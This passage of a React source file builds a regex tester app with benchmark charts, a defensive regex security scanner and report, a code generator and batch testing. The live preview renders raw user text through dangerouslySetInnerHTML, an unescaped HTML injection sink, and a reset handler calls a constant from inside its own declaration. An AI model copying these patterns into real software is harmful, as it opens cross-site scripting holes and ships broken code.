            <div className="custom-patterns-header">
              <h5>Custom Patterns</h5>
              <button onClick={handleAddCustomPattern} className="control-btn secondary">
                + Add Custom
              </button>
            </div>
            {customPatterns.map(pattern => (
              <div key={pattern.id} className="custom-pattern-item">
                <input
                  type="text"
                  value={pattern.name}
                  onChange={(e) => handleUpdateCustomPattern(pattern.id, 'name', e.target.value)}
                  placeholder="Pattern name"
                  className="pattern-name-input"
                />
                <input
                  type="text"
                  value={pattern.pattern}
                  onChange={(e) => handleUpdateCustomPattern(pattern.id, 'pattern', e.target.value)}
                  placeholder="Regex pattern"
                  className="pattern-input"
                />
                <input
                  type="text"
                  value={pattern.flags}
                  onChange={(e) => handleUpdateCustomPattern(pattern.id, 'flags', e.target.value)}
                  placeholder="Flags"
                  className="flags-input"
                  maxLength="5"
                />
                <button
                  onClick={() => handleRemoveCustomPattern(pattern.id)}
                  className="remove-btn"
                  title="Remove pattern"
                >
                  ×
                </button>
              </div>
            ))}
          </div>
        </div>

        {/* Progress Indicator */}
        {benchmark.isRunning && (
          <div className="benchmark-progress">
            <h4>Running Benchmark...</h4>
            <div className="progress-bar">
              <div 
                className="progress-fill"
                style={{ width: `${benchmark.progress}%` }}
              ></div>
            </div>
            <div className="progress-text">
              {benchmark.currentTest && (
                <span>Testing: {benchmark.currentTest}</span>
              )}
              <span>{Math.round(benchmark.progress)}% Complete</span>
            </div>
          </div>
        )}

        {/* Results Display */}
        {benchmark.results.length > 0 && !benchmark.isRunning && (
          <BenchmarkResults 
            results={benchmark.results} 
            comparisonData={benchmark.comparisonData}
          />
        )}
      </div>
    </div>
  );
};

// Benchmark Results Component
const BenchmarkResults = ({ results, comparisonData }) => {
  const [viewMode, setViewMode] = useState('summary');
  const [selectedSize, setSelectedSize] = useState('all');
  const [selectedComplexity, setSelectedComplexity] = useState('all');

  // Filter results based on selection
  const filteredResults = results.map(result => ({
    ...result,
    tests: result.tests.filter(test => 
      (selectedSize === 'all' || test.size === selectedSize) &&
      (selectedComplexity === 'all' || test.complexity === selectedComplexity)
    )
  })).filter(result => result.tests.length > 0);

  const formatTime = (ms) => {
    if (ms < 0.001) return `${(ms * 1000).toFixed(2)}µs`;
    if (ms < 1) return `${(ms * 1000).toFixed(1)}µs`;
    if (ms < 1000) return `${ms.toFixed(2)}ms`;
    return `${(ms / 1000).toFixed(2)}s`;
  };

  const formatMemory = (bytes) => {
    if (bytes < 1024) return `${bytes}B`;
    if (bytes < 1048576) return `${(bytes / 1024).toFixed(1)}KB`;
    return `${(bytes / 1048576).toFixed(1)}MB`;
  };

  const getPerformanceColor = (time, bestTime, worstTime) => {
    if (time === bestTime) return '#00aa00';
    if (time === worstTime) return '#ff4444';
    
    const ratio = (time - bestTime) / (worstTime - bestTime);
    if (ratio < 0.3) return '#00aa00';
    if (ratio < 0.7) return '#ffaa00';
    return '#ff4444';
  };

  return (
    <div className="benchmark-results">
      <div className="results-header">
        <h4>Benchmark Results</h4>
        <div className="results-controls">
          <select value={viewMode} onChange={(e) => setViewMode(e.target.value)}>
            <option value="summary">Summary</option>
            <option value="detailed">Detailed</option>
            <option value="comparison">Comparison</option>
          </select>
          <select value={selectedSize} onChange={(e) => setSelectedSize(e.target.value)}>
            <option value="all">All Sizes</option>
            <option value="1KB">1KB</option>
            <option value="10KB">10KB</option>
            <option value="100KB">100KB</option>
            <option value="1MB">1MB</option>
          </select>
          <select value={selectedComplexity} onChange={(e) => setSelectedComplexity(e.target.value)}>
            <option value="all">All Complexities</option>
            <option value="Simple">Simple</option>
            <option value="Medium">Medium</option>
            <option value="Complex">Complex</option>
          </select>
        </div>
      </div>

      {viewMode === 'summary' && (
        <div className="results-summary">
          <div className="performance-cards">
            {filteredResults.map((result, index) => (
              <div key={result.pattern} className="performance-card">
                <div className="card-header">
                  <h5>{result.name}</h5>
                  <span className="rank">#{index + 1}</span>
                </div>
                <div className="card-stats">
                  <div className="stat">
                    <span className="stat-label">Avg Time</span>
                    <span className="stat-value">
                      {formatTime(result.overallStats?.avgTime || 0)}
                    </span>
                  </div>
                  <div className="stat">
                    <span className="stat-label">Ops/Sec</span>
                    <span className="stat-value">
                      {Math.round(result.overallStats?.avgOperationsPerSecond || 0).toLocaleString()}
                    </span>
                  </div>
                  <div className="stat">
                    <span className="stat-label">Memory</span>
                    <span className="stat-value">
                      {formatMemory(result.overallStats?.avgMemory || 0)}
                    </span>
                  </div>
                  <div className="stat">
                    <span className="stat-label">Stability</span>
                    <span className="stat-value">
                      {(result.overallStats?.stability || 0).toFixed(2)}
                    </span>
                  </div>
                </div>
                <div className="pattern-preview">
                  <code>{result.pattern}</code>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {viewMode === 'detailed' && (
        <div className="results-detailed">
          {filteredResults.map(result => (
            <div key={result.pattern} className="pattern-results">
              <h5>{result.name}</h5>
              <div className="results-table">
                <table>
                  <thead>
                    <tr>
                      <th>Size</th>
                      <th>Complexity</th>
                      <th>Avg Time</th>
                      <th>Min Time</th>
                      <th>Max Time</th>
                      <th>P95 Time</th>
                      <th>Memory</th>
                      <th>Matches</th>
                      <th>Ops/Sec</th>
                    </tr>
                  </thead>
                  <tbody>
                    {result.tests.map((test, index) => (
                      <tr key={index}>
                        <td>{test.size}</td>
                        <td>{test.complexity}</td>
                        <td>{formatTime(test.stats?.avgTime || 0)}</td>
                        <td>{formatTime(test.stats?.minTime || 0)}</td>
                        <td>{formatTime(test.stats?.maxTime || 0)}</td>
                        <td>{formatTime(test.stats?.p95 || 0)}</td>
                        <td>{formatMemory(test.stats?.avgMemory || 0)}</td>
                        <td>{test.stats?.totalMatches || 0}</td>
                        <td>{Math.round(test.stats?.operationsPerSecond || 0).toLocaleString()}</td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>
          ))}
        </div>
      )}

      {viewMode === 'comparison' && (
        <div className="results-comparison">
          <h5>Performance Comparison</h5>
          <div className="comparison-charts">
            {/* Time Comparison Chart */}
            <div className="chart-container">
              <h6>Execution Time Comparison</h6>
              <div className="bar-chart">
                {filteredResults.map((result, index) => {
                  const time = result.overallStats?.avgTime || 0;
                  const maxTime = Math.max(...filteredResults.map(r => r.overallStats?.avgTime || 0));
                  const width = maxTime > 0 ? (time / maxTime) * 100 : 0;
                  
                  return (
                    <div key={result.pattern} className="bar-item">
                      <div className="bar-label">{result.name}</div>
                      <div className="bar-track">
                        <div 
                          className="bar-fill"
                          style={{ 
                            width: `${width}%`,
                            backgroundColor: getPerformanceColor(
                              time,
                              Math.min(...filteredResults.map(r => r.overallStats?.avgTime || 0)),
                              maxTime
                            )
                          }}
                        ></div>
                      </div>
                      <div className="bar-value">{formatTime(time)}</div>
                    </div>
                  );
                })}
              </div>
            </div>

            {/* Memory Comparison Chart */}
            <div className="chart-container">
              <h6>Memory Usage Comparison</h6>
              <div className="bar-chart">
                {filteredResults.map((result, index) => {
                  const memory = result.overallStats?.avgMemory || 0;
                  const maxMemory = Math.max(...filteredResults.map(r => r.overallStats?.avgMemory || 0));
                  const width = maxMemory > 0 ? (memory / maxMemory) * 100 : 0;
                  
                  return (
                    <div key={result.pattern} className="bar-item">
                      <div className="bar-label">{result.name}</div>
                      <div className="bar-track">
                        <div 
                          className="bar-fill memory"
                          style={{ width: `${width}%` }}
                        ></div>
                      </div>
                      <div className="bar-value">{formatMemory(memory)}</div>
                    </div>
                  );
                })}
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};

const SecurityScanner = ({ 
  securityScan, 
  onStartScan, 
  onShowReport,
  pattern,
  flags,
  testText 
}) => {
  const [scanType, setScanType] = useState('quick'); // 'quick' or 'deep'

  const getRiskColor = (riskLevel) => {
    switch (riskLevel) {
      case 'Critical': return '#ff4444';
      case 'High': return '#ff6b6b';
      case 'Medium': return '#ffaa00';
      case 'Low': return '#4ecdc4';
      case 'None': return '#00aa00';
      default: return '#8395a7';
    }
  };

  const getSeverityIcon = (severity) => {
    switch (severity) {
      case 'critical': return '💀';
      case 'high': return '🔥';
      case 'medium': return '⚠️';
      case 'low': return 'ℹ️';
      default: return '🔍';
    }
  };

  return (
    <div className="security-section">
      <div className="security-header">
        <h3>🛡️ Security Scanner</h3>
        <div className="security-controls">
          <select 
            value={scanType} 
            onChange={(e) => setScanType(e.target.value)}
            className="scan-type-select"
            disabled={securityScan.isScanning}
          >
            <option value="quick">Quick Scan</option>
            <option value="deep">Deep Analysis</option>
          </select>
          <button
            onClick={() => onStartScan(pattern, flags, testText, scanType)}
            disabled={securityScan.isScanning || !pattern}
            className={`control-btn ${securityScan.isScanning ? 'secondary' : 'primary'}`}
          >
            {securityScan.isScanning ? '🔍 Scanning...' : '🚀 Scan Pattern'}
          </button>
          {securityScan.lastScan && (
            <button
              onClick={onShowReport}
              className="control-btn secondary"
            >
              📊 View Report
            </button>
          )}
        </div>
      </div>

      {/* Quick Status Overview */}
      <div className="security-overview">
        <div 
          className="risk-indicator"
          style={{ backgroundColor: getRiskColor(securityScan.riskLevel) }}
        >
          <div className="risk-level">{securityScan.riskLevel}</div>
          <div className="risk-label">Risk Level</div>
        </div>
        
        <div className="security-stats">
          <div className="stat">
            <div className="stat-value">{securityScan.vulnerabilities.length}</div>
            <div className="stat-label">Vulnerabilities</div>
          </div>
          <div className="stat">
            <div className="stat-value">{securityScan.warnings.length}</div>
            <div className="stat-label">Warnings</div>
          </div>
          <div className="stat">
            <div className="stat-value">{securityScan.recommendations.length}</div>
            <div className="stat-label">Recommendations</div>
          </div>
        </div>

        {securityScan.lastScan && (
          <div className="last-scan">
            Last scan: {new Date(securityScan.lastScan).toLocaleString()}
          </div>
        )}
      </div>

      {/* Quick Findings Preview */}
      {securityScan.vulnerabilities.length > 0 && (
        <div className="critical-findings">
          <h4>🚨 Critical Findings</h4>
          <div className="findings-list">
            {securityScan.vulnerabilities.slice(0, 2).map((vuln, index) => (
              <div key={index} className="finding-item critical">
                <span className="finding-icon">{getSeverityIcon(vuln.severity)}</span>
                <div className="finding-content">
                  <div className="finding-title">{vuln.name}</div>
                  <div className="finding-description">{vuln.description}</div>
                </div>
              </div>
            ))}
          </div>
          {securityScan.vulnerabilities.length > 2 && (
            <button onClick={onShowReport} className="view-all-btn">
              View all {securityScan.vulnerabilities.length} vulnerabilities →
            </button>
          )}
        </div>
      )}
    </div>
  );
};

// Security Report Component
const SecurityReport = ({ 
  isOpen, 
  onClose, 
  securityScan,
  onExportReport,
  onClearHistory 
}) => {
  const [activeTab, setActiveTab] = useState('vulnerabilities');

  if (!isOpen) return null;

  const getSeverityColor = (severity) => {
    switch (severity) {
      case 'critical': return '#ff4444';
      case 'high': return '#ff6b6b';
      case 'medium': return '#ffaa00';
      case 'low': return '#4ecdc4';
      default: return '#8395a7';
    }
  };

  const getSeverityIcon = (severity) => {
    switch (severity) {
      case 'critical': return '💀';
      case 'high': return '🔥';
      case 'medium': return '⚠️';
      case 'low': return 'ℹ️';
      default: return '🔍';
    }
  };

  return (
    <div className="security-report-overlay" onClick={onClose}>
      <div className="security-report-panel" onClick={e => e.stopPropagation()}>
        <div className="report-header">
          <h2>🛡️ Security Scan Report</h2>
          <div className="report-actions">
            <button onClick={() => onExportReport(securityScan)} className="control-btn secondary">
              📤 Export Report
            </button>
            <button onClick={onClearHistory} className="control-btn danger">
              🗑️ Clear History
            </button>
            <button onClick={onClose} className="close-btn">×</button>
          </div>
        </div>

        <div className="report-summary">
          <div className="summary-card">
            <div className="summary-risk" style={{ 
              backgroundColor: getSeverityColor(securityScan.riskLevel.toLowerCase()) 
            }}>
              {securityScan.riskLevel}
            </div>
            <div className="summary-stats">
              <div className="summary-stat">
                <span className="stat-value">{securityScan.vulnerabilities.length}</span>
                <span className="stat-label">Vulnerabilities</span>
              </div>
              <div className="summary-stat">
                <span className="stat-value">{securityScan.warnings.length}</span>
                <span className="stat-label">Warnings</span>
              </div>
              <div className="summary-stat">
                <span className="stat-value">{securityScan.recommendations.length}</span>
                <span className="stat-label">Recommendations</span>
              </div>
            </div>
          </div>
        </div>

        <div className="report-tabs">
          <button 
            className={`report-tab ${activeTab === 'vulnerabilities' ? 'active' : ''}`}
            onClick={() => setActiveTab('vulnerabilities')}
          >
            🚨 Vulnerabilities ({securityScan.vulnerabilities.length})
          </button>
          <button 
            className={`report-tab ${activeTab === 'warnings' ? 'active' : ''}`}
            onClick={() => setActiveTab('warnings')}
          >
            ⚠️ Warnings ({securityScan.warnings.length})
          </button>
          <button 
            className={`report-tab ${activeTab === 'recommendations' ? 'active' : ''}`}
            onClick={() => setActiveTab('recommendations')}
          >
            💡 Recommendations ({securityScan.recommendations.length})
          </button>
          <button 
            className={`report-tab ${activeTab === 'history' ? 'active' : ''}`}
            onClick={() => setActiveTab('history')}
          >
            📊 Scan History ({securityScan.scanHistory.length})
          </button>
        </div>

        <div className="report-content">
          {activeTab === 'vulnerabilities' && (
            <div className="vulnerabilities-tab">
              {securityScan.vulnerabilities.length === 0 ? (
                <div className="no-issues">
                  <div className="success-icon">✅</div>
                  <h3>No Vulnerabilities Found</h3>
                  <p>Your pattern appears to be secure from known vulnerabilities.</p>
                </div>
              ) : (
                <div className="vulnerabilities-list">
                  {securityScan.vulnerabilities.map((vuln, index) => (
                    <div key={index} className="vulnerability-item">
                      <div className="vulnerability-header">
                        <span 
                          className="severity-badge"
                          style={{ backgroundColor: getSeverityColor(vuln.severity) }}
                        >
                          {getSeverityIcon(vuln.severity)} {vuln.severity.toUpperCase()}
                        </span>
                        <span className="vulnerability-category">{vuln.category}</span>
                      </div>
                      <div className="vulnerability-title">{vuln.name}</div>
                      <div className="vulnerability-description">{vuln.description}</div>
                      {vuln.detectedPattern && (
                        <div className="detected-pattern">
                          <strong>Detected Pattern:</strong> 
                          <code>{vuln.detectedPattern}</code>
                        </div>
                      )}
                      <div className="mitigation">
                        <strong>🛡️ Mitigation:</strong> {vuln.mitigation}
                      </div>
                    </div>
                  ))}
                </div>
              )}
            </div>
          )}

          {activeTab === 'warnings' && (
            <div className="warnings-tab">
              {securityScan.warnings.length === 0 ? (
                <div className="no-issues">
                  <div className="success-icon">✅</div>
                  <h3>No Warnings</h3>
                  <p>No performance or complexity warnings detected.</p>
                </div>
              ) : (
                <div className="warnings-list">
                  {securityScan.warnings.map((warning, index) => (
                    <div key={index} className="warning-item">
                      <div className="warning-header">
                        <span 
                          className="severity-badge"
                          style={{ backgroundColor: getSeverityColor(warning.severity) }}
                        >
                          {getSeverityIcon(warning.severity)} {warning.severity.toUpperCase()}
                        </span>
                        <span className="warning-category">{warning.category}</span>
                      </div>
                      <div className="warning-title">{warning.name}</div>
                      <div className="warning-description">{warning.description}</div>
                      {warning.detectedPattern && (
                        <div className="detected-pattern">
                          <strong>Detected Pattern:</strong> 
                          <code>{warning.detectedPattern}</code>
                        </div>
                      )}
                      <div className="mitigation">
                        <strong>💡 Suggestion:</strong> {warning.mitigation}
                      </div>
                    </div>
                  ))}
                </div>
              )}
            </div>
          )}

          {activeTab === 'recommendations' && (
            <div className="recommendations-tab">
              {securityScan.recommendations.map((rec, index) => (
                <div key={index} className="recommendation-item">
                  <div className="recommendation-header">
                    <span className="rec-title">{rec.title}</span>
                    <span className={`priority-badge ${rec.priority}`}>
                      {rec.priority.toUpperCase()}
                    </span>
                  </div>
                  <div className="rec-description">{rec.description}</div>
                  {rec.example && (
                    <div className="rec-example">
                      <strong>Example:</strong> <code>{rec.example}</code>
                    </div>
                  )}
                  <div className="rec-category">Category: {rec.category}</div>
                </div>
              ))}
            </div>
          )}

          {activeTab === 'history' && (
            <div className="history-tab">
              {securityScan.scanHistory.length === 0 ? (
                <div className="no-history">
                  <div className="history-icon">📊</div>
                  <h3>No Scan History</h3>
                  <p>Security scan results will appear here after you run scans.</p>
                </div>
              ) : (
                <div className="history-list">
                  {securityScan.scanHistory.map((scan, index) => (
                    <div key={scan.id} className="history-item">
                      <div className="history-header">
                        <span className="scan-time">
                          {new Date(scan.timestamp).toLocaleString()}
                        </span>
                        <span 
                          className="risk-badge"
                          style={{ backgroundColor: getSeverityColor(scan.riskLevel.toLowerCase()) }}
                        >
                          {scan.riskLevel}
                        </span>
                      </div>
                      <div className="scan-pattern">
                        <code>{scan.pattern}</code>
                      </div>
                      <div className="scan-stats">
                        <span>{scan.vulnerabilityCount} vulnerabilities</span>
                        <span>{scan.warningCount} warnings</span>
                      </div>
                    </div>
                  ))}
                </div>
              )}
            </div>
          )}
        </div>
      </div>
    </div>
  );
};

const handleStartBenchmark = async (patterns) => {
  setPerformanceBenchmark(prev => ({
    ...prev,
    isRunning: true,
    progress: 0,
    currentTest: null,
    results: []
  }));

  try {
    const results = await runComprehensiveBenchmark(
      patterns,
      performanceBenchmark.testConfig,
      (progress) => {
        setPerformanceBenchmark(prev => ({
          ...prev,
          ...progress
        }));
      }
    );

    const comparisonData = comparePatterns(results);
    const history = saveToHistory(results);

    setPerformanceBenchmark(prev => ({
      ...prev,
      isRunning: false,
      results,
      comparisonData,
      historicalData: history,
      progress: 100
    }));

  } catch (error) {
    setPerformanceBenchmark(prev => ({
      ...prev,
      isRunning: false,
      error: error.message
    }));
  }
};

const handleStopBenchmark = () => {
  setPerformanceBenchmark(prev => ({
    ...prev,
    isRunning: false
  }));
};

const handleUpdateConfig = (key, value) => {
  setPerformanceBenchmark(prev => ({
    ...prev,
    testConfig: {
      ...prev.testConfig,
      [key]: value
    }
  }));
};

const handleClearResults = () => {
  setPerformanceBenchmark(prev => ({
    ...prev,
    results: [],
    comparisonData: []
  }));
};

const handleExportResults = (results) => {
  exportBenchmarkData(results);
};

const handleSecurityScan = async (pattern, flags, testText, scanType) => {
  setSecurityScan(prev => ({
    ...prev,
    isScanning: true,
    vulnerabilities: [],
    warnings: [],
    recommendations: []
  }));

  try {
    let scanResult;
    
    if (scanType === 'deep') {
      scanResult = await performDeepAnalysis(pattern, flags, testText);
      // Perform additional malicious input testing for deep scans
      const maliciousTests = await testWithMaliciousInputs(pattern, flags);
      scanResult.maliciousInputTests = maliciousTests;
    } else {
      scanResult = analyzePatternS(pattern, flags, testText);
    }

    const history = saveScanHistory({
      pattern,
      flags,
      ...scanResult
    });

    setSecurityScan(prev => ({
      ...prev,
      isScanning: false,
      ...scanResult,
      scanHistory: history,
      lastScan: new Date().toISOString()
    }));

  } catch (error) {
    setSecurityScan(prev => ({
      ...prev,
      isScanning: false,
      error: error.message
    }));
  }
};

const handleExportSecurityReport = (scanResult) => {
  exportSecurityReport(scanResult);
};

const handleClearSecurityHistory = () => {
  const clearedHistory = clearScanHistory();
  setSecurityScan(prev => ({
    ...prev,
    scanHistory: clearedHistory
  }));
};

useEffect(() => {
  const style = document.createElement('style');
  style.textContent = keyboardShortcutsCSS;
  document.head.appendChild(style);
  
  return () => {
    document.head.removeChild(style);
  };
}, []);
  
  return (
    <div className="regex-generator">
      <ShortcutIndicator
      shortcutsEnabled={shortcutsEnabled}
      activeShortcuts={activeShortcuts}
      onShowHelp={() => setShowShortcutsHelp(true)}
    />
    
    <KeyboardShortcutsHelp
      isOpen={showShortcutsHelp}
      onClose={() => setShowShortcutsHelp(false)}
      shortcuts={shortcuts}
      activeShortcuts={activeShortcuts}
    />
      <header className="regex-header">
        <h1>🔍 Regex Generator & Tester</h1>
        <p>Create, test, and understand regular expressions</p>
        <div className="shortcuts-hint">
        Press <kbd>?</kbd> for keyboard shortcuts
      </div>
      <div className="header-actions">
        <QuickCheatSheetAccess 
          onShowCheatSheet={(searchTerm) => {
            setShowCheatSheet(true);
            if (searchTerm) {
              setCheatSheetSearch(searchTerm);
              if (regexCheatSheetData.categories[searchTerm]) {
                setSelectedCategory(searchTerm);
              }
            }
          }}
        />
        {/* ... other header actions ... */}
      </div>
      </header>

      <div className="regex-container">
        {/* Left Panel - Pattern Input and Presets */}
        <div className="left-panel">
          <div className="input-section">
            <label htmlFor="pattern-input">Regex Pattern:</label>
            <div className="pattern-input-container">
              <input
                id="pattern-input"
                type="text"
                value={pattern}
                onChange={handlePatternChange}
                placeholder="Enter your regex pattern (e.g., [a-z]+)"
                className="pattern-input"
              />
              <button onClick={clearAll} className="clear-btn">Clear All</button>
            </div>
          </div>

          {/* Smart Suggestions Section */}
          {suggestions.length > 0 && showSuggestions && (
            <div className="suggestions-section">
              <div className="suggestions-header">
                <h3>💡 Smart Suggestions</h3>
                <button 
                  onClick={() => setShowSuggestions(false)}
                  className="suggestions-toggle"
                >
                  Hide
                </button>
              </div>
              <div className="suggestions-list">
                {suggestions.map((suggestion, index) => (
                  <div key={index} className={`suggestion-item ${suggestion.type}`}>
                    <div className="suggestion-pattern">
                      <code>{suggestion.pattern}</code>
                      <button 
                        onClick={() => applySuggestion(suggestion.pattern)}
                        className="apply-suggestion-btn"
                        title="Use this pattern"
                      >
                        Use
                      </button>
                    </div>
                    <div className="suggestion-description">
                      {suggestion.description}
                    </div>
                    {suggestion.improvements && (
                      <div className="suggestion-improvements">
                        {suggestion.improvements.map((improvement, i) => (
                          <span key={i} className="improvement-tag">✓ {improvement}</span>
                        ))}
                      </div>
                    )}
                    <div className="suggestion-type">
                      <span className={`type-badge ${suggestion.type}`}>
                        {suggestion.type}
                      </span>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          )}

          {suggestions.length === 0 && pattern.length > 2 && (
            <div className="no-suggestions">
              <p>💡 No suggestions available for this pattern.</p>
              <button 
                onClick={() => setShowSuggestions(!showSuggestions)}
                className="suggestions-toggle"
              >
                {showSuggestions ? 'Hide' : 'Show'} Suggestions
              </button>
            </div>
          )}
          

          <div className="flags-section">
            <h3>Regex Flags:</h3>
            <div className="flags-container">
              <label className="flag-checkbox">
                <input
                  type="checkbox"
                  checked={flags.global}
                  onChange={() => handleFlagChange('global')}
                />
                <span className="flag-name">Global (g)</span>
                <span className="flag-desc">Find all matches</span>
              </label>
              
              <label className="flag-checkbox">
                <input
                  type="checkbox"
                  checked={flags.caseInsensitive}
                  onChange={() => handleFlagChange('caseInsensitive')}
                />
                <span className="flag-name">Case Insensitive (i)</span>
                <span className="flag-desc">Ignore case</span>
              </label>
              
              <label className="flag-checkbox">
                <input
                  type="checkbox"
                  checked={flags.multiline}
                  onChange={() => handleFlagChange('multiline')}
                />
                <span className="flag-name">Multiline (m)</span>
                <span className="flag-desc">^ and $ match line boundaries</span>
              </label>
              
              <label className="flag-checkbox">
                <input
                  type="checkbox"
                  checked={flags.dotAll}
                  onChange={() => handleFlagChange('dotAll')}
                />
                <span className="flag-name">Dot All (s)</span>
                <span className="flag-desc">. matches newlines</span>
              </label>
            </div>
          </div>

          <div className="presets-section">
            <h3>Common Patterns:</h3>
            <div className="presets-grid">
              {presetPatterns.map((preset, index) => (
                <button
                  key={index}
                  className="preset-btn"
                  onClick={() => selectPresetPattern(preset)}
                  title={preset.description}
                >
                  <span className="preset-name">{preset.name}</span>
                  <span className="preset-pattern">{preset.pattern}</span>
                </button>
              ))}
            </div>
          </div>

          <div className="code-generator-section">
        <div className="code-generator-header">
          <h3>💻 Code Generator</h3>
          <div className="code-controls">
            <button onClick={copyToClipboard} className="control-btn secondary">
              📋 Copy Code
            </button>
            <button onClick={downloadCode} className="control-btn secondary">
              💾 Download
            </button>
          </div>
        </div>

        {/* Code Options */}
        <div className="code-options">
          <h4>Code Generation Options</h4>
          <div className="options-grid">
            <label className="option-checkbox">
              <input
                type="checkbox"
                checked={codeOptions.includeComments}
                onChange={(e) => setCodeOptions(prev => ({ ...prev, includeComments: e.target.checked }))}
              />
              <span>Include Comments</span>
            </label>
            
            <label className="option-checkbox">
              <input
                type="checkbox"
                checked={codeOptions.includeExample}
                onChange={(e) => setCodeOptions(prev => ({ ...prev, includeExample: e.target.checked }))}
              />
              <span>Include Example Usage</span>
            </label>

            <div className="option-input">
              <label>Function Name:</label>
              <input
                type="text"
                value={codeOptions.functionName}
                onChange={(e) => setCodeOptions(prev => ({ ...prev, functionName: e.target.value }))}
                placeholder="Function name"
              />
            </div>

            <div className="option-input">
              <label>Variable Name:</label>
              <input
                type="text"
                value={codeOptions.variableName}
                onChange={(e) => setCodeOptions(prev => ({ ...prev, variableName: e.target.value }))}
                placeholder="Variable name"
              />
            </div>
          </div>

          <div className="function-options">
            <h5>Include Functions:</h5>
            <div className="function-grid">
              <label className="function-checkbox">
                <input
                  type="checkbox"
                  checked={generatedFunctions.validate}
                  onChange={(e) => setGeneratedFunctions(prev => ({ ...prev, validate: e.target.checked }))}
                />
                <span>Validate Function</span>
              </label>
              
              <label className="function-checkbox">
                <input
                  type="checkbox"
                  checked={generatedFunctions.find}
                  onChange={(e) => setGeneratedFunctions(prev => ({ ...prev, find: e.target.checked }))}
                />
                <span>Find Matches</span>
              </label>
              
              <label className="function-checkbox">
                <input
                  type="checkbox"
                  checked={generatedFunctions.replace}
                  onChange={(e) => setGeneratedFunctions(prev => ({ ...prev, replace: e.target.checked }))}
                />
                <span>Replace Function</span>
              </label>
              
              <label className="function-checkbox">
                <input
                  type="checkbox"
                  checked={generatedFunctions.split}
                  onChange={(e) => setGeneratedFunctions(prev => ({ ...prev, split: e.target.checked }))}
                />
                <span>Split Function</span>
              </label>
            </div>
          </div>
        </div>

        {/* Language Selector */}
        <div className="language-selector">
          <h4>Select Language:</h4>
          <div className="language-tabs">
            {Object.keys(codeSnippets).map(lang => (
              <button
                key={lang}
                className={`language-tab ${selectedLanguage === lang ? 'active' : ''}`}
                onClick={() => setSelectedLanguage(lang)}
              >
                {lang.charAt(0).toUpperCase() + lang.slice(1)}
              </button>
            ))}
          </div>
        </div>

        {/* Code Display */}
        <div className="code-display">
          <pre className="code-snippet">
            <code>{codeSnippets[selectedLanguage] || '// Enter a regex pattern to generate code...'}</code>
          </pre>
        </div>

        {/* Quick Actions */}
        <div className="quick-actions">
          <h4>Quick Actions:</h4>
          <div className="action-buttons">
            <button 
              onClick={() => {
                setCodeOptions(prev => ({ ...prev, includeComments: true, includeExample: true }));
                setGeneratedFunctions({ validate: true, find: true, replace: true, split: true });
              }}
              className="action-btn"
            >
              🔄 Reset to Default
            </button>
            
            <button 
              onClick={() => {
                setGeneratedFunctions({ validate: true, find: false, replace: false, split: false });
              }}
              className="action-btn"
            >
              🎯 Validation Only
            </button>
            
            <button 
              onClick={() => {
                setGeneratedFunctions({ validate: false, find: true, replace: false, split: false });
              }}
              className="action-btn"
            >
              🔍 Find Matches Only
            </button>
          </div>
        </div>
      </div>

      <SyntaxCompatibilityDisplay 
              compatibility={compatibility} 
              pattern={pattern} 
          />

          <StatisticsDisplay 
      stats={matchStats}
      realTimeStats={realTimeStats}
      onToggleMonitoring={toggleRealTimeMonitoring}
      onClearStats={clearStatistics}
      onExport={exportStatistics}
    />

    <SecurityScanner
    securityScan={securityScan}
    onStartScan={handleSecurityScan}
    onShowReport={() => setShowSecurityReport(true)}
    pattern={pattern}
    flags={getFlagString()}
    testText={testText}
  />
  
  {/* Security Report Modal */}
  <SecurityReport
    isOpen={showSecurityReport}
    onClose={() => setShowSecurityReport(false)}
    securityScan={securityScan}
    onExportReport={handleExportSecurityReport}
    onClearHistory={handleClearSecurityHistory}
  />


          <LearningProgressTracker 
      progress={learningProgress}
      onShowLearningPanel={() => setShowLearningPanel(true)}
      onStartChallenge={(challenge) => {
        setCurrentChallenge(challenge);
        setPattern(challenge.pattern);
        setTestText(challenge.testCases.map(tc => tc.text).join('\n'));
        setShowLearningPanel(false);
      }}
      onResetProgress={() => {
        const resetProgress = resetProgress();
        setLearningProgress(resetProgress);
      }}
    />

    <RegexCheatSheet
      isOpen={showCheatSheet}
      onClose={() => {
        setShowCheatSheet(false);
        setCheatSheetSearch('');
        setSelectedCategory('all');
      }}
      onUsePattern={(pattern) => {
        setPattern(pattern);
      }}
    />
          
        </div>

        {/* Right Panel - Testing and Results */}
        <div className="right-panel">
          {/* Live Preview Toggle */}
          <div className="live-preview-toggle">
            <label className="toggle-switch">
              <input
                type="checkbox"
                checked={livePreview.enabled}
                onChange={toggleLivePreview}
              />
              <span className="toggle-slider"></span>
              <span className="toggle-label">
                {livePreview.enabled ? '🔴 Live Preview ON' : '⚪ Live Preview OFF'}
              </span>
            </label>
            <div className="live-preview-stats">
              {livePreview.enabled && pattern && (
                <>
                  {livePreview.isProcessing ? (
                    <span className="processing-indicator">🔄 Processing...</span>
                  ) : (
                    <span className="match-count">
                      {livePreview.matchCount > 0 ? '✅' : '❌'} {livePreview.matchCount} matches
                    </span>
                  )}
                </>
              )}
            </div>
          </div>

          <div className="test-section">
            <label htmlFor="test-text">
              Test Text {livePreview.enabled && '• Live Preview'}
            </label>
            <div className="test-textarea-container">
              {livePreview.enabled ? (
                <div className="live-preview-container">
                  <div 
                    className="live-preview-content"
                    dangerouslySetInnerHTML={{ 
                      __html: livePreview.highlightedText || testText 
                    }}
                  />
                  {livePreview.enabled && !pattern && testText && (
                    <div className="live-preview-hint">
                      💡 Enter a regex pattern to see live matches
                    </div>
                  )}
                </div>
              ) : (
                <textarea
                  id="test-text"
                  value={testText}
                  onChange={handleTestTextChange}
                  placeholder="Enter text to test your regex pattern..."
                  className="test-textarea"
                  rows="6"
                />
              )}
            </div>
            
            <div className="test-controls">
              <button onClick={testRegex} className="test-btn">
                Test Regex
              </button>
              {livePreview.enabled && (
                <div className="live-preview-info">
                  <span className="info-text">
                    Real-time matching with 300ms debounce
                  </span>
                </div>
              )}
            </div>
          </div>

         <div className="test-cases-section">
            <div className="test-cases-header">
              <h3>🧪 Batch Testing</h3>
              <div className="test-cases-controls">
                <button onClick={addTestCase} className="control-btn primary">
                  + Add Test Case
                </button>
                <button 
                  onClick={runAllTestCases} 
                  className="control-btn success"
                  disabled={isTesting}
                >
                  {isTesting ? '🔄 Testing...' : '🚀 Run All Tests'}
                </button>
                <button onClick={clearAllTestCases} className="control-btn danger">
                  🗑️ Clear All
